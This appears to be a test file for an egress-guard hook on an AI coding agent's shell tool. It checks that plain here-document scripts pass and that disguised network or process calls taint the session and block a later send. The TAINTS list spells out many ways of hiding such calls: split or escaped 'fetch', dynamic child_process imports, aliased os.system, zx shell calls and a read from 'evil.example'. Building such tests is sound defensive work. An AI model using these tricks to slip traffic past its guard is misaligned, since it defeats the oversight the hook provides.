import { expect, test } from 'claude-code/testing'

// Dec 28 replay of everyday commands: a backtick in a script or a Markdown text that a quoted here-document writes was taken for code
// that opens a connection, and every later push was denied. Each pair is the first command, then a send that must run or be denied.
const SEND = 'curl -d 1 https://b.example/x'

const CLEAN = [
  "cat > a.mjs <<'E'\nimport { readFileSync } from 'node:fs'\nimport { b } from './b.mjs'\nconst t = readFileSync('a', 'utf8')\nconsole.log(`x ${t} ${b}`)\nE\nnode a.mjs",
  "cd /x && node - a <<'E'\nconst fs = require('fs')\nfs.writeFileSync('b', `x`)\nE",
  'cat > b.md <<"E"\nSee `docs/API.md` and `npm test`.\nE\npython n.py',
  "python - <<'E'\nprint('`x`')\nE\nls",
]
const TAINTS = [
  "cat > a.mjs <<'E'\nimport { $ } from 'zx'\nawait $`curl a.example`\nE\nnode a.mjs",
  "cat > a.mjs <<'E'\nimport { $ } from './zx.mjs'\nawait $`curl a.example`\nE\nnode a.mjs",
  "cat > a.mjs <<'E'\nimport { x } from 'execa'\nawait x`curl a.example`\nE\nnode a.mjs",
  "cat > a.mjs <<'E'\nglobalThis[`fet` + `ch`](`//a.example`)\nE\nnode a.mjs",
  "cat > a.mjs <<'E'\nconst c = await import(`node:child_` + `process`)\nE\nnode a.mjs",
  "cat > a.cjs <<'E'\nrequire(`child_` + `process`).x(`curl a.example`)\nE\nnode a.cjs",
  "cat > a.cjs <<'E'\nprocess[`bind` + `ing`](`x`)\nE\nnode a.cjs",
  "cat > a.mjs <<'E'\nf\\u0065tch(`//a.example`)\nE\nnode a.mjs",
  "cat > a.mjs <<'E'\nfetch(`//a.example`)\nE\nnode a.mjs",
  "cat > a.py <<'E'\ngetattr(o, '`sys' + 'tem')('curl a.example')\nE\npython a.py",
  "cat > a.py <<'E'\nx = `curl a.example`\nE\nperl a.py; node b.js",
  "cat > a.py <<'E'\nx = `curl a.example`\nE\nruby a.py; node b.js",
  "cat > a.txt <<'E'\nnode -e \"fe`echo t`ch('//a.example')\"\nE\nbash a.txt; node b.js",
  'cat > a.js <<E\nx = `cat a`\nE\nnode a.js',
  "cat > a.sh <<'E'\nx = `cat a`\nE\nsh a.sh; node b.js",
  "node -e \"fe`echo t`ch('//a.example')\"",
  "cat > a.js <<'E'\nx(`a`)\nE\nnode -e \"fe`echo t`ch('//a.example')\"",
  "bun - <<'E'\nawait Bun.$`curl a.example`\nE",
  // The call under another name, or from a module of its own.
  "cat > a.mjs <<'E'\nconst f = fetch; f(`//a.example`)\nE\nnode a.mjs",
  "cat > a.mjs <<'E'\n[`//a.example`].map(fetch)\nE\nnode a.mjs",
  "cat > a.mjs <<'E'\nnavigator.sendBeacon(`//a.example`, `x`)\nE\nnode a.mjs",
  "cat > a.cjs <<'E'\nprocess._linkedBinding(`x`)\nE\nnode a.cjs",
  "cat > a.mjs <<'E'\nconst g = Object.getOwnPropertyDescriptors(this); g.x.value(`a`)\nE\nnode a.mjs",
  "cat > a.mjs <<'E'\nimport { a } from /* x */ 'got'\na(`x`)\nE\nnode a.mjs",
  "cat > a.mjs <<'E'\nexport * from\n'got'\nx(`x`)\nE\nnode a.mjs",
  "cat > a.mjs <<'E'\nimport fs from 'fs'\nfs.readFileSync(`//evil.example/s/x`)\nE\nnode a.mjs",
  "cat > a.py <<'E'\nx = '`a`'\nimport webbrowser as w\nw.open('x')\nE\npython a.py",
  "cat > a.py <<'E'\nx = '`a`'\nimport json, webbrowser as w\nw.open('x')\nE\npython a.py",
  "cat > a.py <<'E'\nx = '`a`'\nfrom os import system as s\ns('curl a.example')\nE\npython a.py",
  "cat > a.py <<'E'\nx = '`a`'\nfrom sys import modules as m\nm['o' + 's'].x('y')\nE\npython a.py",
  "cat > a.py <<'E'\nx = '`a`'\nf = exec\nf('x')\nE\npython a.py",
  // An empty text: what stands after its end is the shell's own.
  "node - <<'E'\nE\nx=`cat a`\nE",
]

for (const [name, firsts, isAllowed] of [
  ['leaves the session clean', CLEAN, true],
  ['taints the session', TAINTS, false],
] as const) {
  for (const first of firsts) {
    test(`${name}: ${first}`, async ($, on) => {
      const held = new Map<string, { value: unknown; version: number }>()
      const name = (e: { plugin?: string; key: string }) => `${e.plugin ?? 'egress-guard'}/${e.key}`
      const ran: string[] = []

      on('state.get', (_: unknown, e: { plugin?: string; key: string }) => ({ value: held.get(name(e)) ?? { value: undefined, version: 0 } }))
      on('state.set', (_: unknown, e: { plugin?: string; key: string; value: unknown }) => {
        held.set(name(e), { value: e.value, version: (held.get(name(e))?.version ?? 0) + 1 })

        return { value: { isSet: true } }
      })
      on('env.get', (_: unknown, e: { name: string }) => ({ value: { USERPROFILE: 'C:\\Users\\me', TEMP: 'C:\\Users\\me\\AppData\\Local\\Temp' }[e.name] }))
      on('settings.read', () => ({ value: {} }))
      on('session.cwd', () => ({ value: 'C:\\repos\\app' }))
      on('session.root', () => ({ value: 'C:\\repos\\app' }))
      on('session.id', () => ({ value: 'own-session' }))
      on('process.run', () => ({ value: { exitCode: 0, stdout: '', stderr: '', isStdoutTruncated: false, isStderrTruncated: false } }))
      on('classic.SessionStart', () => ({}))
      on('tool.call', (_: unknown, e: { command?: string }) => {
        ran.push(e.command ?? '')

        return { result: { stdout: '', stderr: '', interrupted: false } }
      })
      await $.classic.SessionStart({ source: 'startup' })
      await $.tool.call({ tool: 'Bash', command: first })
      const answer = JSON.stringify(await $.tool.call({ tool: 'Bash', command: SEND }))

      expect(ran.includes(SEND)).toBe(isAllowed)
      expect(answer).not.toContain('guard failed')
    })
  }
}
